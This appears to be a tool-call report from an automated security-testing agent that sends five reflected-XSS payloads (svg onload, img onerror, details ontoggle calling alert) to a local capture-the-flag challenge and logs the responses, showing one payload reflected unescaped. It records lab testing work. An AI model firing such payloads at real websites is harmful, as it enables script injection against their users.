# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-2
- **Call ID**: 3ENhKhRndNonjs2jf4BshVQcO9C

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32806
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /page?name=<svg onload=alert('XSS')>
    /page?name=<svg/onload=alert`XSS`>
    /page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E
    /page?name=<img src=x onerror=alert('XSS')>
    /page?name=<details open ontoggle=alert('XSS')>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=<details open ontoggle=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [1/5] /page?name=<svg onload=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [4/5] /page?name=<img src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [3/5] /page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E -> Status: 200, Size: 941 bytes
[info] [2/5] /page?name=<svg/onload=alert`XSS`> -> Status: 200, Size: 938 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-724945364.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=<details open ontoggle=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;details open ontoggle=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #1 ---
Path: /page?name=<svg onload=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;svg onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #4 ---
Path: /page?name=<img src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #3 ---
Path: /page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E
Status: 200
Size: 941 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 03:21:13 GMT
Content-Length: 941


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svg onload=alert('XSS')>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=<svg/onload=alert`XSS`>
Status: 200
Size: 938 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 03:21:13 GMT
Content-Length: 938


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svgonload=alert`XSS`>
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=<details open ontoggle=alert('XSS')>    0        0         
[info] 1      /page?name=<svg onload=alert('XSS')>               0        0         
[info] 4      /page?name=<img src=x onerror=alert('XSS')>        0        0         
[info] 3      /page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E   200      941       
[info] 2      /page?name=<svg/onload=alert`XSS`>                 200      938       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
